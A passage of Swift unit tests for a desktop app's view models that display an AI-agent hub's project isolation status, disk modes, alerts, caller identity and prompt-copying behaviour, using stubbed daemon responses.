        await stub.set(.projectsList, .json(#"[{"root":"/x","access":"restricted","providers":["claude","codex"],"isolation":"isolated","required":["L1-hooks"],"observed":[{"layer":"L1-hooks","app":null,"status":"active","evidence":"e"},{"layer":"L3-os-isolation","app":"claude","status":"active","evidence":"e"}]}]"#))
        let m = AppModels(client: stub)
        await m.load(.restricted)
        #expect(rows(m.restricted.presentation).first?.badge == "hooks-only (not isolated)")
    }

    @Test func cursorL2UnknownIsExplained() async {
        let stub = StubFixtures.withRequestedShapes()
        await stub.set(.projectsList, .json(#"[{"root":"/x","access":"restricted","providers":[],"isolation":"hooks-only (not isolated)","required":["L2-app-controls"],"observed":[{"layer":"L2-app-controls","app":"cursor","status":"unknown","evidence":"not measured"}]}]"#))
        let m = AppModels(client: stub)
        await m.load(.restricted)
        #expect(rows(m.restricted.presentation).first?.detail?.contains("Cursor not measured yet") == true)
    }

    @Test func notAvailableOnAPublishedOnlyDaemon() async {
        let (m, _) = await loadedModels(.publishedWithR1)
        guard case .error(let t, _, _) = m.restricted.presentation.body else { Issue.record("\(m.restricted.presentation.body)"); return }
        #expect(t == "Not available yet")
    }
}

@MainActor
@Suite("8. Disk & quota")
struct DiskScreenTests {
    @Test func everyModeHasAnExplanation() async {
        for mode in ["normal", "thin", "pinned-only", "read-only", "something-new"] {
            let stub = StubFixtures.publishedWithR1()
            await stub.set(.status, .json(StubFixtures.status(diskMode: mode)))
            let m = AppModels(client: stub)
            await m.load(.disk)
            let row = rows(m.disk.presentation).first { $0.id == "mode" }
            #expect(row?.detail?.isEmpty == false, "\(mode)")
            if mode == "something-new" { #expect(row?.title == "Mode: Unknown") }
        }
    }

    @Test func quotaNotYetAvailableIsARowNotAScreenError() async {
        let (m, _) = await loadedModels(.publishedWithR1)
        #expect(rows(m.disk.presentation).contains { $0.title.contains("arrives with M6") })
    }

    @Test func quotaShowsPinnedBytes() async {
        let (m, _) = await loadedModels(.requestedShapes)
        #expect(rows(m.disk.presentation).contains { $0.detail?.contains("pinned") == true })
    }
}

@MainActor
@Suite("9. Alerts (requested shape R10)")
struct AlertsScreenTests {
    @Test func criticalAlertMarkedSeenByAnAgentStaysOnTop() async {
        // review I4 / probe p10
        let (m, _) = await loadedModels(.requestedShapes)
        let r = rows(m.alerts.presentation)
        #expect(r.prefix(2).map(\.id).sorted() == ["01JAL1", "01JAL3"])
        #expect(r.first { $0.id == "01JAL3" }?.badge == "Marked seen by codex, not you")
        #expect(r.first { $0.id == "01JAL3" }?.tone == .critical)
    }

    @Test func ackIsAHandoff() async throws {
        let (m, stub) = await loadedModels(.requestedShapes)
        let ack = m.alerts.presentation.actions.first { $0.id == "ack:01JAL1" }
        guard case .cliHandoff(let changes, let cmd)? = ack?.kind else { Issue.record("no ack hand-off"); return }
        #expect(cmd == "aihub alerts ack 01JAL1")
        #expect(changes == ["Marks the alert as seen by you; it does not fix the cause"])
        await m.alerts.perform(try #require(ack))
        #expect(!(await stub.calledMethods().contains(.alertAck)))
    }

    @Test func noAlerts() async {
        let (m, _) = await loadedModels(.empty)
        guard case .empty = m.alerts.presentation.body else { Issue.record("not empty"); return }
    }

    @Test func notYetAvailable() async {
        let (m, _) = await loadedModels(.publishedWithR1)
        guard case .error(let t, _, _) = m.alerts.presentation.body else { Issue.record("not error"); return }
        #expect(t == "Not available yet")
    }
}

@MainActor
@Suite("Fix round 2: identity, take-over copy rule")
struct FixRound2Tests {
    @Test func statusShowsHowTheHubIdentifiesThisApp() async {
        // review N2: `whoami` (kernel peer) + `meta.caller` (derived identity) explain every not-found.
        let (m, _) = await loadedModels(.publishedToday)
        let r = rows(m.status.presentation)
        #expect(r.first { $0.id == "me-caller" }?.title == "AI Hub identifies this app as an unidentified caller (unknown-agent), identity not proven")
        #expect(r.first { $0.id == "me-peer" }?.title == "Kernel peer seen by the daemon: pid 4242, uid 501")
        for s in Screen.allCases {
            #expect(presentation(m, s).banners.contains { $0.text == ScreenContext.unprovenText }, "\(s)")
        }
    }

    @Test func identityIsNotGuessedBeforeASuccessfulReply() async {
        // meta.caller only comes with a successful fn.* reply; until then the app says so (request R15).
        let m = AppModels(client: StubFixtures.publishedHub())
        await m.load(.status)
        #expect(rows(m.status.presentation).first { $0.id == "me-caller" }?.title.hasPrefix("Not known yet") == true)
        #expect(!m.status.presentation.banners.contains { $0.text == ScreenContext.unprovenText })
    }

    @Test func withR1TheUnprovenBannerIsGone() async {
        let (m, _) = await loadedModels(.publishedWithR1)
        #expect(!presentation(m, .timeline).banners.contains { $0.text == ScreenContext.unprovenText })
        #expect(rows(m.status.presentation).first { $0.id == "me-caller" }?.title == "AI Hub identifies this app as you")
    }

    @Test func promptIsNotCopiedWhenTheDaemonStopsAnswering() async throws {
        // review N5
        var copied: [String] = []
        let stub = StubFixtures.publishedWithR1()
        let m = AppModels(client: stub, copyToClipboard: { copied.append($0) })
        await m.load(.takeOver)
        let action = try #require(m.takeOver.presentation.actions.first { $0.id == "prompt:codex" })
        await stub.set(.healthCheck, .error(.daemonDown))
        await m.takeOver.perform(action)
        #expect(copied.isEmpty)
        #expect(rows(m.takeOver.presentation).contains { $0.id == "not-copied" })
    }

    @Test func copiedPromptShowsTheReadinessVerdict() async throws {
        var copied: [String] = []
        let stub = StubFixtures.publishedWithR1()
        await stub.set(.healthCheck, .json(StubFixtures.healthDegraded))
        let m = AppModels(client: stub, copyToClipboard: { copied.append($0) })
        await m.load(.takeOver)
        await m.takeOver.perform(try #require(m.takeOver.presentation.actions.first { $0.id == "prompt:codex" }))
        #expect(copied.count == 1)
        let row = rows(m.takeOver.presentation).first { $0.id == "copied" }
        #expect(row?.title.contains("readiness: degraded") == true)
        #expect(row?.tone == .warning)
    }

    @Test func copyButtonsAreDisabledWhileTheDaemonIsDown() async {
        let stub = StubFixtures.publishedWithR1()
        let m = AppModels(client: stub)
        await m.load(.takeOver)
        await stub.set(.status, .error(.daemonDown))
        await m.hub.refresh()
        #expect(m.takeOver.presentation.actions.filter { $0.id.hasPrefix("prompt:") }.allSatisfy { !$0.enabled })
    }
}
